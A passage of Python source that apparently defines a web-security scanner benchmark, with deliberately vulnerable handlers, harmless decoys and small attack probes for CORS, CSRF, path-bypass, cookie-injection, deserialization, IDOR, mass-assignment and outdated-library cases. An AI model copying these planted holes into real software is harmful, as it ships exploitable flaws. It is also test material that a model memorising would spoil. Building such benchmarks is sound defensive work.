variant("cors-reflection", "suffix-match", "page", [], _cors(lambda o: o.endswith("acme.test")), _cors_attack,
        "An origin check tests the end of the host, so notacme.test passes.")
variant("cors-reflection", "null-origin", "page", [],
        _cors(lambda o: o in ("null", "https://app.acme.test")), _cors_attack,
        "An origin allowlist includes null, which sandboxed frames send.")
variant("cors-reflection", "regex-dot", "page", [],
        _cors(lambda o: re.fullmatch(r"https?://app.acme.test", o) is not None), _cors_attack,
        "An origin pattern leaves its dots unescaped.")


def _wildcard(scope):
    def make(ctx, case, safe):
        def handler(request):
            fields = (("Access-Control-Allow-Origin", "*"),) if not safe or scope == "public" else ()
            data = ({"plans": [{"name": "Team", "price": 12}, {"name": "Business", "price": 24}], "scope": "public"}
                    if scope == "public" else {"queue_depth": 42, "db_primary": "db-1.internal", "scope": "internal"})
            return json_reply(data, fields=fields)
        return handler
    return make


def _wildcard_attack(probe, case):
    response = probe.send(case, {}, headers=(("Origin", "http://oracle.invalid"),))
    return response.header("Access-Control-Allow-Origin") == "*" and '"scope": "internal"' in response.body


variant("cors-wildcard", "internal-metrics", "page", [], _wildcard("internal"), _wildcard_attack,
        "An internal metrics endpoint, reachable only from the office network, allows any origin to read it.")
decoy("cors-wildcard", "public-plans", "page", [], lambda ctx, case: _wildcard("public")(ctx, case, False),
      _wildcard_attack, "A public price list allows any origin, as it should.", copies=2)


# ==== CSRF ============================================================================================

def _csrf(label, field, sample):
    def make(ctx, case, safe):
        store = ctx.state.setdefault(case.id, {"value": sample})
        token = ctx.csrf
        action = case.related[0]

        def form_page(request):
            hidden = f'<input type="hidden" name="csrf_token" value="{token}">' if safe else ""
            return page(label, f'<form method="post" action="{action}">{hidden}<label>{field} <input name="{field}" '
                               f'value="{html.escape(store["value"])}"></label><button>Save</button></form>',
                        user=request.user)

        def change(request):
            if safe and (request.method != "POST" or request.form.get("csrf_token") != token):
                return page(label, "<p class=error>Your session expired. Reload the page.</p>", status=403,
                            user=request.user)
            value = request.form.get(field) if request.method == "POST" else request.query.get(field)
            if value:
                store["value"] = value[:100]
            return page(label, "<p>Saved.</p>", user=request.user)
        ctx.route("POST", action, change)
        ctx.route("GET", action, change)
        return form_page
    return make


def _csrf_attack(field):
    def attack(probe, case):
        probe.get(case.related[0] + f"?{field}=oracle-{case.id}")
        return f"oracle-{case.id}" in probe.send(case, {}).body
    return attack


variant("csrf", "email-change", "page", [], _csrf("Account email", "email", "ada@acme.test"),
        _csrf_attack("email"), "An account form has no anti-CSRF token, and its handler also takes GET, which "
        "SameSite=Lax cookies allow.", member=True, related=1)
variant("csrf", "payout-account", "page", [], _csrf("Payout account", "iban", "GB33BUKB20201555555555"),
        _csrf_attack("iban"), "A payout form has no anti-CSRF token and accepts GET.", member=True, related=1)


def _search_form(ctx, case):
    return lambda request: page("Find a project", '<form method="get" action="/explore/"><input name="q">'
                                '<button>Search</button></form>', user=request.user)


decoy("csrf", "search-form", "page", [], _search_form, lambda probe, case: False,
      "A search form that changes nothing has no token, as it need not.", copies=2)


# ==== Access checks and methods =======================================================================

def _admin_mount(ctx, case, safe):
    """An admin page behind a path check: the bug checks the raw path, the router a normalised one."""
    admin = case.path

    def normalise(path):
        path = unquote(path)
        path = re.sub(r";[^/]*", "", path)
        path = re.sub(r"/+", "/", path)
        path = re.sub(r"(/\.)+(?=/|$)", "", path)
        return path.rstrip("/") or "/"

    def handler(request):
        raw = request.path
        override = request.headers.get("x-original-url") or request.headers.get("x-rewrite-url")
        target = normalise(override) if override and not safe else normalise(raw)
        blocked = (normalise(raw) == admin or (override and normalise(override) == admin)) if safe else raw == admin
        if target == admin and not blocked:
            return page("Admin console", "<p>Users: 214. Pending invites: 3.</p><a href='#'>Export all users</a>")
        if target == admin:
            return page("Forbidden", "<p>You do not have access to this page.</p>", status=403)
        return page("Not found", "<p>No such page.</p>", status=404)
    return handler


def _bypass_attack(probe, case):
    for target, headers in ((case.path + "/", ()), (case.path + "/.", ()), (case.path + ";x", ()),
                            ("/" + case.path, ()), ("/", (("X-Original-URL", case.path),))):
        if "Admin console" in probe.get(target, headers=headers, host=case.host).body:
            return True
    return False


variant("forbidden-bypass", "admin-path", "probe", [], _admin_mount, _bypass_attack,
        "An admin page is refused by an exact path match, but the router also accepts /admin/, /admin;x and "
        "X-Original-URL.", copies=2)


def _methods(ctx, case, safe):
    store = ctx.state.setdefault(case.id, {})

    def handler(request):
        if request.method == "TRACE" and not safe:
            echo = f"TRACE {request.path} HTTP/1.1\r\n" + "".join(f"{k}: {v}\r\n" for k, v in request.headers.items())
            return Reply(echo, ctype="message/http")
        if request.method in ("PUT", "DELETE") and not safe:
            if request.method == "PUT":
                store[request.path] = request.body.decode("utf-8", "replace")
                return Reply(b"", status=201)
            store.pop(request.path, None)
            return Reply(b"", status=204)
        if request.method == "OPTIONS":
            allow = "GET, HEAD, OPTIONS" if safe else "GET, HEAD, OPTIONS, PUT, DELETE, TRACE"
            return Reply(b"", status=204, fields=(("Allow", allow),))
        if request.method in ("GET", "HEAD"):
            if request.path in store:
                return Reply(store[request.path], ctype="text/plain")
            return page("Shared files", "<p>Files are uploaded by the sync client.</p>")
        return page("Method not allowed", "<p>Not allowed.</p>", status=405,
                    fields=(("Allow", "GET, HEAD, OPTIONS"),))
    return handler


def _method_attack(probe, case):
    probe.send_raw(case, "PUT", case.path + "oracle.txt", b"oracle-put")
    stored = "oracle-put" in probe.get(case.path + "oracle.txt", host=case.host).body
    traced = probe.send_raw(case, "TRACE", case.path, b"").header("Content-Type") == "message/http"
    return stored or traced


variant("insecure-method", "webdav-folder", "probe", [], _methods, _method_attack,
        "A shared folder left WebDAV's PUT and DELETE, and TRACE, enabled.", copies=2)


def _rest_options(ctx, case):
    def handler(request):
        if request.method == "OPTIONS":
            return Reply(b"", status=204, fields=(("Allow", "GET, PUT, DELETE, OPTIONS"),))
        if request.method in ("PUT", "DELETE"):
            return json_reply({"error": "authentication required"}, status=401,
                              fields=(("WWW-Authenticate", 'Bearer realm="api"'),))
        return json_reply({"id": 7, "name": "Q3 plan"})
    return handler


def _rest_attack(probe, case):
    response = probe.send_raw(case, "PUT", case.path, b'{"name": "x"}')
    return response.status in (200, 201, 204)


decoy("insecure-method", "rest-resource", "probe", [], _rest_options, _rest_attack,
      "A REST resource lists PUT and DELETE, which need a token it does not have.", copies=2)


# ==== Errors and disclosures ==========================================================================

_STACK = re.compile(r"Traceback \(most recent call last\)|\bat [\w.$]+\([\w]+\.java:\d+\)|"
                    r"(?:\n|\\n)\s+at .+?:\d+:\d+|on line (?:<b>)?\d+|DEBUG = True")


def _error(render):
    def make(ctx, case, safe):
        def handler(request):
            value = str(request.arg(case.param, case.location))
            if safe:
                return (json_reply({"error": "internal error", "reference": "a1f3c9"}, status=500)
                        if case.location == "json" else error_page())
            return render(value, request)
        return handler
    return make


def _error_attack(probe, case):
    first = probe.send(case, {})
    second = probe.send(case, {case.param: case.sample(case.param) + "zq"})
    return bool(_STACK.search(first.body) and _STACK.search(second.body) and "zq" in second.body)


_PY = ('<pre>Traceback (most recent call last):\n  File "/srv/acme/app/reports.py", line 88, in export\n'
       '    writer = WRITERS[fmt]\nKeyError: {}</pre>')
variant("error-disclosure", "python-traceback", "query", [P("format", "xlsx")],
        _error(lambda v, r: page("Internal Server Error", _PY.format(html.escape(repr(v))), status=500)),
        _error_attack, "An export with an unknown format shows the Python traceback.")
variant("error-disclosure", "java-stack", "query", [P("period", "2026-13")],
        _error(lambda v, r: page("Error", f"<pre>java.time.format.DateTimeParseException: Text '{html.escape(v)}' "
                                          "could not be parsed\n\tat java.base/java.time.format.DateTimeFormatter"
                                          ".parseResolved0(DateTimeFormatter.java:2106)\n\tat com.acme.reports."
                                          "PeriodParser.parse(PeriodParser.java:41)</pre>", status=500)),
        _error_attack, "A report with a bad period shows the Java stack trace.")
variant("error-disclosure", "node-stack", "json", [P("view", "{bad")],
        _error(lambda v, r: json_reply({"error": f"SyntaxError: Unexpected token 'b', \"{v}\" is not valid JSON",
                                        "stack": "SyntaxError: Unexpected token\n    at JSON.parse (<anonymous>)\n"
                                                 "    at /app/src/routes/filters.js:42:23"}, status=500)),
        _error_attack, "A Node API returns the error's stack in its JSON.")
variant("error-disclosure", "php-warning", "query", [P("view", "grid")],
        _error(lambda v, r: page("Catalogue", f"<br />\n<b>Warning</b>:  Undefined array key \"{html.escape(v)}\" in "
                                              "<b>/var/www/html/catalog.php</b> on line <b>27</b><br />\n<p>No items.</p>")),
        _error_attack, "A PHP page prints a warning with its file path.")
variant("error-disclosure", "django-debug", "query", [P("id", "abc")],
        _error(lambda v, r: page("Page not found (404)", f"<p>No Invoice matches the given query: {html.escape(v)}.</p>"
                                                         "<p>You're seeing this error because you have <code>DEBUG = "
                                                         "True</code> in your Django settings file.</p>", status=404)),
        _error_attack, "A Django site runs with DEBUG on.")
_POST = ("<article><h2>Reading a Python traceback</h2><p>Start at the bottom:</p><pre>Traceback (most recent call "
         "last):\n  File \"app.py\", line 3, in &lt;module&gt;\n    main()\nKeyError: 'user'</pre></article>")
decoy("error-disclosure", "blog-traceback", "query", [P("topic", "debugging")],
      lambda ctx, case: lambda request: page("Engineering blog", _POST, user=request.user), _error_attack,
      "A blog post shows an example traceback.", copies=2)


def _headers_case(vulnerable_fields, safe_fields=()):
    def make(ctx, case, safe):
        def handler(request):
            fields = safe_fields if safe else vulnerable_fields
            server = dict(fields).get("Server", "acme")
            return page("Status", "<p>All systems normal.</p>", user=request.user, server=server,
                        fields=tuple((k, v) for k, v in fields if k != "Server"))
        return handler
    return make


def _version_attack(probe, case):
    response = probe.send(case, {})
    return any(re.search(r"\d+\.\d+", response.header(name)) for name in ("Server", "X-Powered-By", "X-AspNet-Version"))


variant("version-disclosure", "server-version", "page", [], _headers_case((("Server", "nginx/1.18.0"),),
                                                                          (("Server", "nginx"),)),
        _version_attack, "A reverse proxy names its exact version.")
variant("version-disclosure", "powered-by", "page", [], _headers_case((("X-Powered-By", "PHP/7.4.3"),)),
        _version_attack, "A PHP back end adds X-Powered-By with its version.")
variant("version-disclosure", "aspnet-version", "page", [], _headers_case((("X-AspNet-Version", "4.0.30319"),)),
        _version_attack, "An ASP.NET site sends X-AspNet-Version.")


def _ip_attack(probe, case):
    body = probe.send(case, {}).body
    return bool(re.search(r"\b(?:10|192\.168|172\.(?:1[6-9]|2\d|3[01]))(?:\.\d{1,3}){2,3}(?![\d.]|/\d)", body))


variant("private-ip", "json-upstream", "page", [],
        lambda ctx, case, safe: lambda r: json_reply({"status": "ok", "node": "app-03.internal" if safe
                                                      else "10.20.4.17:8080", "uptime": 86400}),
        _ip_attack, "A health endpoint names the back end's private address.")
variant("private-ip", "html-comment", "page", [],
        lambda ctx, case, safe: lambda r: page("Pricing", "<p>Plans from $12.</p>" + (
            "<!-- rendered by app-03 -->" if safe else "<!-- rendered by app-03 (192.168.12.40) -->"), user=r.user),
        _ip_attack, "A template leaves the server's address in a comment.")
decoy("private-ip", "network-docs", "page", [],
      lambda ctx, case: lambda r: page("Network requirements", "<p>Allow outbound traffic from your private ranges "
                                       "(10.0.0.0/8, 172.16.0.0/12 and 192.168.0.0/16) to our relay.</p>", user=r.user),
      _ip_attack, "Documentation names the private address ranges.", copies=2)

_TEST_CARDS = {"4242424242424242", "4000056655665556", "5555555555554444", "378282246310005"}


def _luhn(number):
    digits = [int(d) for d in number][::-1]
    return sum(d if i % 2 == 0 else (d * 2 - 9 if d * 2 > 9 else d * 2) for i, d in enumerate(digits)) % 10 == 0


def _card_attack(probe, case):
    body = probe.send(case, {}).body
    for match in re.finditer(r"\b(?:\d[ -]?){13,16}\b", body):
        number = re.sub(r"\D", "", match.group(0))
        if 13 <= len(number) <= 16 and _luhn(number) and number not in _TEST_CARDS:
            return True
    return False


variant("pii-disclosure", "invoice-card", "page", [],
        lambda ctx, case, safe: lambda r: page("Invoice INV-2041", "<p>Paid by card <code>" + (
            "•••• •••• •••• 6467" if safe else "4539 1488 0343 6467") + "</code>.</p>", user=r.user),
        _card_attack, "An invoice shows the full card number.")
decoy("pii-disclosure", "test-cards", "page", [],
      lambda ctx, case: lambda r: page("Testing payments", "<p>In test mode use the card <code>4242 4242 4242 4242"
                                       "</code> with any future date.</p>", user=r.user),
      _card_attack, "Payment docs show the well-known test card number.", copies=2)

_SERIALIZED = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAAAeA=="


def _opaque(case):
    """An encrypted state value: random-looking bytes, not a serialized object."""
    return base64.b64encode(hashlib.sha256(case.id.encode()).digest() * 2).decode()


def _view_state(ctx, case, safe):
    value = _opaque(case) if safe else _SERIALIZED
    return lambda r: page("Order form", f'<form method="post" action="{case.path}"><input type="hidden" '
                          f'name="javax.faces.ViewState" value="{value}"><input type="hidden" name="csrf_token" '
                          'value="@CSRF@"><input name="qty" value="1"><button>Order</button></form>', user=r.user)


def _state_cookie(ctx, case, safe):
    value = _opaque(case) if safe else _SERIALIZED
    return lambda r: page("Saved view", "<p>Your view is saved.</p>", user=r.user,
                          fields=(("Set-Cookie", f"ui_state={value}; Path=/; HttpOnly; SameSite=Lax"),))


def _serialized_export(ctx, case, safe):
    if safe:
        return lambda r: json_reply({"report": "q3", "rows": 3})
    return lambda r: Reply(base64.b64decode(_SERIALIZED), ctype="application/x-java-serialized-object")


def _serial_attack(probe, case):
    response = probe.send(case, {})
    values = re.findall(r'name="javax.faces.ViewState" value="([^"]+)"', response.body)
    values += [v.split("=", 1)[1].split(";")[0] for v in response.headers_named("Set-Cookie") if "=" in v]
    if response.header("Content-Type").startswith("application/x-java-serialized-object"):
        return True
    for value in values:
        try:
            if base64.b64decode(value)[:4] == b"\xac\xed\x00\x05":
                return True
        except ValueError:
            continue
    return False


variant("java-serialization", "jsf-view-state", "page", [], _view_state, _serial_attack,
        "A JSF form keeps its view state as a serialized object, neither signed nor encrypted.")
variant("java-serialization", "state-cookie", "page", [], _state_cookie, _serial_attack,
        "A saved view is kept in a cookie as a serialized object.")
variant("java-serialization", "serialized-export", "page", [], _serialized_export, _serial_attack,
        "A report export returns a serialized Java object, as Spring's HTTP invoker does.")


def _session_url(ctx, case, safe):
    return lambda r: page("Dashboard", "<p>Welcome.</p>", user=r.user)


def _session_attack(probe, case):
    return any(name.lower() in ("phpsessid", "jsessionid", "sessid") for name, _ in case.fields)


variant("session-id-url", "phpsessid", "query", [F("PHPSESSID", "9f3c6a0e2b7d41c8a5e6f0b1c2d3e4f5")],
        _session_url, _session_attack, "Links carry the PHP session ID in the query.", extras=False,
        mechanisms=("link", "sitemap", "pagination"), twin_fields=(F("ref", "dashboard"),))


def _credential_form(ctx, case, safe):
    def handler(request):
        if safe and request.method == "GET" and request.query:
            return page("Method not allowed", "<p>Use the form.</p>", status=405)
        user = request.arg(case.n("username"), case.location)
        password = request.arg(case.n("password"), case.location)
        if user == "ada" and password == "correct-horse-battery":
            return page("Supplier portal", "<p>Welcome back, ada.</p>")
        return page("Supplier sign-in", "<p class=error>Invalid credentials.</p>")
    return handler


def _credential_attack(probe, case):
    target = f"{case.path}?{case.n('username')}=ada&{case.n('password')}=correct-horse-battery"
    return "Welcome back" in probe.get(target).body


variant("credentials-url", "get-sign-in", "query", [F("username", "ada"), F("password", "not-my-password")],
        _credential_form, _credential_attack, "A sign-in form submits with GET, so the password is in the URL.",
        extras=False, mechanisms=("form",), twin_shape="form")


# ==== Headers, cookies and policies ===================================================================

def _framing(fields, drop, head=""):
    def make(ctx, case, safe):
        def handler(request):
            if safe:
                return page("Account settings", "<p>Change your password and devices here.</p>", user=request.user,
                            fields=(("Content-Security-Policy", csp("@NONCE@", "'self'")),), drop=("x-frame-options",))
            return page("Account settings", "<p>Change your password and devices here.</p>", user=request.user,
                        fields=fields, drop=drop, head=head)
        return handler
    return make


def _framable(response):
    policies = [p for p in response.headers_named("Content-Security-Policy")]
    for policy in policies:
        match = re.search(r"frame-ancestors\s+([^;]+)", policy)
        if match:
            return "'none'" not in match.group(1) and "'self'" != match.group(1).strip()
    options = [v.strip().upper() for v in response.headers_named("X-Frame-Options")]
    return not (len(options) == 1 and options[0] in ("DENY", "SAMEORIGIN"))


_NO_ANCESTORS = csp("@NONCE@").replace("; frame-ancestors 'self'", "")
variant("clickjacking", "no-headers", "page", [],
        _framing((("Content-Security-Policy", _NO_ANCESTORS),), ("x-frame-options",)),
        lambda probe, case: _framable(probe.send(case, {})),
        "A settings page sends neither X-Frame-Options nor frame-ancestors.", exempt=frozenset({"csp-weak"}))
variant("clickjacking", "allow-from", "page", [],
        _framing((("Content-Security-Policy", _NO_ANCESTORS), ("X-Frame-Options", "ALLOW-FROM https://partner.example")),
                 ()),
        lambda probe, case: _framable(probe.send(case, {})),
        "A page relies on X-Frame-Options ALLOW-FROM, which current browsers ignore.", exempt=frozenset({"csp-weak"}))
variant("clickjacking", "meta-only", "page", [],
        _framing((("Content-Security-Policy", _NO_ANCESTORS),), ("x-frame-options",),
                 '<meta http-equiv="X-Frame-Options" content="DENY">'),
        lambda probe, case: _framable(probe.send(case, {})),
        "A page sets X-Frame-Options in a meta element, which browsers ignore.", exempt=frozenset({"csp-weak"}))


def _policy_case(fields, drop=()):
    def make(ctx, case, safe):
        def handler(request):
            return page("Workspace", "<p>Your projects at a glance.</p>", user=request.user,
                        fields=() if safe else fields, drop=() if safe else drop)
        return handler
    return make


def _no_policy(probe, case):
    return not probe.send(case, {}).headers_named("Content-Security-Policy")


variant("csp-missing", "no-policy", "page", [], _policy_case((), ("content-security-policy",)), _no_policy,
        "A page has no content security policy.")
variant("csp-missing", "report-only", "page", [],
        _policy_case((("Content-Security-Policy-Report-Only", csp("@NONCE@")),), ("content-security-policy",)),
        _no_policy, "A page only reports policy violations and blocks nothing.")


def _weak(policy):
    """Whether a CSP lets injected script run, as a CSP3 browser enforces it."""
    directives = {}
    for part in policy.split(";"):
        words = part.split()
        if words:
            directives.setdefault(words[0].lower(), [w for w in words[1:]])
    script = directives.get("script-src", directives.get("default-src"))
    if script is None:
        return True
    nonce = any(w.startswith(("'nonce-", "'sha256-", "'sha384-", "'sha512-")) for w in script)
    dynamic = "'strict-dynamic'" in script
    if "'unsafe-inline'" in script and not nonce:
        return True
    if not dynamic and any(w in ("*", "https:", "http:", "data:") for w in script):
        return True
    if "base-uri" not in directives:
        return True
    if "object-src" not in directives and "default-src" not in directives:
        return True
    return False


def _weak_attack(probe, case):
    policies = probe.send(case, {}).headers_named("Content-Security-Policy")
    return bool(policies) and all(_weak(p) for p in policies)


variant("csp-weak", "unsafe-inline", "page", [],
        _policy_case((("Content-Security-Policy", "default-src 'self'; script-src 'self' 'unsafe-inline'; "
                                                  "object-src 'none'; base-uri 'none'; frame-ancestors 'self'"),)),
        _weak_attack, "A policy allows inline script.")
variant("csp-weak", "https-scheme", "page", [],
        _policy_case((("Content-Security-Policy", "default-src 'self'; script-src 'self' https:; object-src 'none'; "
                                                  "base-uri 'none'; frame-ancestors 'self'"),)),
        _weak_attack, "A policy allows script from any HTTPS host.")
variant("csp-weak", "no-base-uri", "page", [],
        _policy_case((("Content-Security-Policy", "script-src 'self' 'nonce-@NONCE@'; style-src 'self'; "
                                                  "frame-ancestors 'self'"),)),
        _weak_attack, "A nonce policy without default-src, object-src or base-uri.")
decoy("csp-weak", "strict-dynamic", "page", [],
      lambda ctx, case: lambda r: page("Workspace", "<p>Your projects at a glance.</p>", user=r.user, fields=(
          ("Content-Security-Policy", "default-src 'self'; script-src 'nonce-@NONCE@' 'strict-dynamic' "
                                      "'unsafe-inline' https:; object-src 'none'; base-uri 'none'; form-action 'self'; "
                                      "frame-ancestors 'self'"),)),
      _weak_attack, "A strict CSP3 policy: 'unsafe-inline' and https: are fallbacks that nonces and "
      "'strict-dynamic' switch off.", copies=2)


def _asset(ctype, content):
    def make(ctx, case, safe):
        return lambda r: Reply(content, ctype=ctype, drop=() if safe else ("x-content-type-options",))
    return make


def _sniff_attack(probe, case):
    return probe.send(case, {}).header("X-Content-Type-Options").lower() != "nosniff"


variant("nosniff-missing", "script", "asset", [], _asset("application/javascript", "window.acmeWidgets = {};\n"),
        _sniff_attack, "A script is served without nosniff.")
variant("nosniff-missing", "stylesheet", "asset", [], _asset("text/css", ".banner { color: #036; }\n"),
        _sniff_attack, "A stylesheet is served without nosniff.")
variant("nosniff-missing", "json-feed", "page", [], _asset(JSON, '{"items": []}'), _sniff_attack,
        "A JSON feed is served without nosniff.")

_AUTH_COOKIES = re.compile(r"^(?:remember_token|acme_auth|session|sid|connect\.sid|phpsessid|jsessionid)$", re.I)


def _cookie_case(vulnerable, fixed):
    def make(ctx, case, safe):
        return lambda r: page("Preferences", "<p>Saved.</p>", user=r.user,
                              fields=(("Set-Cookie", fixed if safe else vulnerable),))
    return make


def _cookie_attack(flag):
    def attack(probe, case):
        for value in probe.send(case, {}).headers_named("Set-Cookie"):
            name, _, rest = value.partition("=")
            token, *attributes = rest.split(";")
            attributes = [a.strip().split("=")[0].lower() for a in attributes]
            sensitive = _AUTH_COOKIES.match(name.strip()) or re.fullmatch(r"[0-9a-f]{24,}", token.strip())
            if sensitive and flag not in attributes:
                return True
        return False
    return attack


variant("cookie-httponly", "remember-token", "page", [],
        _cookie_case("remember_token=7c1e4f0a9b2d4c6e8f0a1b2c3d4e5f60; Path=/; Max-Age=2592000; SameSite=Lax",
                     "remember_token=7c1e4f0a9b2d4c6e8f0a1b2c3d4e5f60; Path=/; Max-Age=2592000; HttpOnly; SameSite=Lax"),
        _cookie_attack("httponly"), "A remember-me token cookie is readable by scripts.")
decoy("cookie-httponly", "theme-cookie", "page", [],
      lambda ctx, case: lambda r: page("Preferences", "<p>Saved.</p>", user=r.user,
                                       fields=(("Set-Cookie", "theme=dark; Path=/; Max-Age=31536000; SameSite=Lax"),)),
      _cookie_attack("httponly"), "A theme preference cookie that scripts read on purpose.", copies=2)
variant("cookie-samesite", "auth-cookie", "page", [],
        _cookie_case("acme_auth=3f9a6c1d8e2b4a7c9d0e1f2a3b4c5d6e; Path=/; HttpOnly",
                     "acme_auth=3f9a6c1d8e2b4a7c9d0e1f2a3b4c5d6e; Path=/; HttpOnly; SameSite=Lax"),
        _cookie_attack("samesite"), "An authentication cookie has no SameSite attribute.")


def _poison(ctx, case, safe):
    themes = {"light": "1", "dark": "2"}

    def handler(request):
        value = request.arg(case.param, case.location)
        cookie = themes.get(value, "1") if safe else value
        return page("Appearance", "<p>Saved.</p>", user=request.user,
                    fields=(("Set-Cookie", f"ui_theme={cookie}; Path=/; HttpOnly; SameSite=Lax"),))
    return handler


def _poison_attack(probe, case):
    response = probe.send(case, {case.param: "x; Domain=oracle.invalid"})
    return any("Domain=oracle.invalid" in v for v in response.headers_named("Set-Cookie"))


variant("cookie-poisoning", "theme-copy", "query", [P("theme", "dark")], _poison, _poison_attack,
        "A theme switch copies the request value into a cookie.")
decoy("cookie-poisoning", "theme-allowlist", "query", [P("theme", "dark")],
      lambda ctx, case: lambda request: page("Appearance", "<p>Saved.</p>", user=request.user, fields=((
          "Set-Cookie", "ui_theme=" + (request.arg(case.param, case.location)
                                       if request.arg(case.param, case.location) in ("light", "dark") else "light")
          + "; Path=/; HttpOnly; SameSite=Lax"),)),
      _poison_attack, "A theme switch copies the value into a cookie only when it is light or dark.", copies=2)


# ==== Supply chain ====================================================================================

LIBRARIES = {
    "jquery": ("/*! jQuery v{} | (c) OpenJS Foundation and other contributors | jquery.org/license */\n"
               "!function(e,t){{\"use strict\";}}(window);\n", "1.12.4", "3.7.1", (3, 5, 0)),
    "lodash": ("/**\n * @license\n * Lodash <https://lodash.com/>\n * Copyright OpenJS Foundation and other "
               "contributors <https://openjsf.org/>\n */\n;(function() {{\n  var undefined;\n  var VERSION = '{}';\n"
               "}}.call(this));\n", "4.17.15", "4.18.1", (4, 18, 1)),
    "bootstrap": ("/*!\n * Bootstrap v{} (https://getbootstrap.com/)\n * Copyright 2011-2024 The Bootstrap Authors\n"
                  " */\n!function(t,e){{}}(this);\n", "3.3.6", "5.3.3", (4, 3, 1)),
    "handlebars": ("/**!\n\n @license\n handlebars v{}\n\nCopyright (C) 2011-2019 by Yehuda Katz\n\n*/\n"
                   "(function(){{}})();\n", "4.0.11", "4.7.10", (4, 7, 10)),
    "moment": ("//! moment.js\n//! version : {}\n//! authors : Tim Wood, Iskren Chernev, Moment.js contributors\n"
               ";(function (global, factory) {{}})(this);\n", "2.19.3", "2.31.0", (2, 31, 0)),
}


def _library(name):
    template, old, new, _ = LIBRARIES[name]

    def make(ctx, case, safe):
        return lambda r: Reply(template.format(new if safe else old), ctype="application/javascript")
    return make


def _library_attack(probe, case):
    body = probe.send(case, {}).body
    for name, (_, _, _, fixed) in LIBRARIES.items():
        match = re.search(r"(?:v|version : |VERSION = ')(\d+)\.(\d+)\.(\d+)", body)
        if name in body.lower() and match and tuple(int(g) for g in match.groups()) < fixed:
            return True
    return False


for _name in LIBRARIES:
    variant("vulnerable-library", _name, "asset", [], _library(_name), _library_attack,
            f"A page loads {_name} {LIBRARIES[_name][1]}, which has published vulnerabilities; the fix loads "
            f"{LIBRARIES[_name][2]}, the first release no advisory covers.")

_COMPROMISED = ("polyfill.io", "bootcdn.net", "bootcss.com", "staticfile.net", "staticfile.org")


def _cdn(vulnerable_src, fixed_src, tag="script"):
    def make(ctx, case, safe):
        src = fixed_src if safe else vulnerable_src
        element = (f'<script src="{src}"></script>' if tag == "script"
                   else f'<link rel="stylesheet" href="{src}">')
        return lambda r: page("Charts", f"<p>Usage this month.</p>{element}", user=r.user)
    return make


def _compromised_attack(probe, case):
    return any(any(urlsplit(src).hostname and urlsplit(src).hostname.endswith(domain) for domain in _COMPROMISED)
               for src in re.findall(r'<script[^>]+src="([^"]+)"', probe.send(case, {}).body))


variant("malicious-script-domain", "polyfill-io", "page", [],
        _cdn("https://cdn.polyfill.io/v3/polyfill.min.js?features=default",
             "https://cdnjs.cloudflare.com/polyfill/v3/polyfill.min.js?features=default"),
        _compromised_attack, "A page loads polyfill.io, whose domain was taken over in 2024.",
        exempt=frozenset({"sri-missing"}))
variant("malicious-script-domain", "bootcdn", "page", [],
        _cdn("https://cdn.bootcdn.net/ajax/libs/vue/3.4.21/vue.global.prod.min.js", "/static/vendor/vue.global.prod.js"),
        _compromised_attack, "A page loads a library from bootcdn.net, part of the same takeover.",
        exempt=frozenset({"sri-missing"}))
_SRI = 'integrity="sha384-9nhczxUqK87bcKHh20fSQcTGD4qq5GhayNYSYWqwBkINBhOfQLg/P5HG5lF1urn4" crossorigin="anonymous"'


def _sri(tag, src):
    def make(ctx, case, safe):
        integrity = f" {_SRI}" if safe else ""
        element = (f'<script src="{src}"{integrity}></script>' if tag == "script"
                   else f'<link rel="stylesheet" href="{src}"{integrity}>')
        return lambda r: page("Reports", f"<p>Quarterly charts.</p>{element}", user=r.user)
    return make


def _sri_attack(probe, case):
    body = probe.send(case, {}).body
    for element in re.findall(r"<(?:script|link)\b[^>]*>", body):
        source = re.search(r'(?:src|href)="(https?://[^"]+)"', element)
        if source and "integrity=" not in element:
            return True
    return False


variant("sri-missing", "cdn-script", "page", [],
        _sri("script", "https://cdn.jsdelivr.net/npm/chart.js@4.4.1/dist/chart.umd.min.js"), _sri_attack,
        "A page loads a CDN script without a Subresource Integrity hash.")
variant("sri-missing", "cdn-stylesheet", "page", [],
        _sri("link", "https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css"), _sri_attack,
        "A page loads a CDN stylesheet without a Subresource Integrity hash.")


# ==== Classes no rule covers ==========================================================================

def _receipts(ctx, case, safe):
    def handler(request):
        number = request.arg(case.param, case.location)
        receipt = ctx.receipts.get(number)
        if receipt is None or (safe and receipt["owner"] != request.user):
            return json_reply({"error": "not found"}, status=404)
        return json_reply({"id": int(number), **receipt})
    return handler


def _idor_attack(probe, case):
    return "bob@acme.test" in probe.send(case, {case.param: "201"}).body


variant("idor", "receipt-by-id", "query", [P("id", "101")], _receipts, _idor_attack,
        "A receipt API returns any receipt by number, whoever owns it.", member=True)


def _profile(ctx, case, safe):
    profiles = ctx.state.setdefault(case.id, {})

    def handler(request):
        body = request.json if isinstance(request.json, dict) else {}
        profile = profiles.setdefault(request.user or "guest", {"display_name": "Ada", "role": "member"})
        for key, value in body.items():
            if not safe or key in ("display_name", "timezone"):
                profile[key] = value
        return json_reply({"profile": profile})
    return handler


def _mass_attack(probe, case):
    response = probe.send(case, {"role": "admin"})
    probe.send(case, {"role": "member"})
    return '"role": "admin"' in response.body


variant("mass-assignment", "profile-update", "json", [P("display", "Ada")], _profile, _mass_attack,
        "A profile update copies every field of the body, role included.", member=True)


def _b64(data):
    return base64.urlsafe_b64encode(json.dumps(data, separators=(",", ":")).encode()).rstrip(b"=").decode()


def jwt_token(secret, subject):
    head, body = _b64({"alg": "HS256", "typ": "JWT"}), _b64({"sub": subject, "role": "member"})
    signature = base64.urlsafe_b64encode(hmac.new(secret.encode(), f"{head}.{body}".encode(),
                                                  hashlib.sha256).digest()).rstrip(b"=").decode()
    return f"{head}.{body}.{signature}"


def _jwt(ctx, case, safe):
    def handler(request):
        token = request.headers.get("authorization", "").removeprefix("Bearer ").strip()
        try:
            head, body, signature = token.split(".")
            header = json.loads(base64.urlsafe_b64decode(head + "=" * (-len(head) % 4)))
            claims = json.loads(base64.urlsafe_b64decode(body + "=" * (-len(body) % 4)))
        except (ValueError, TypeError):
            return json_reply({"error": "invalid token"}, status=401)
        expected = base64.urlsafe_b64encode(hmac.new(ctx.secret.encode(), f"{head}.{body}".encode(),
                                                     hashlib.sha256).digest()).rstrip(b"=").decode()
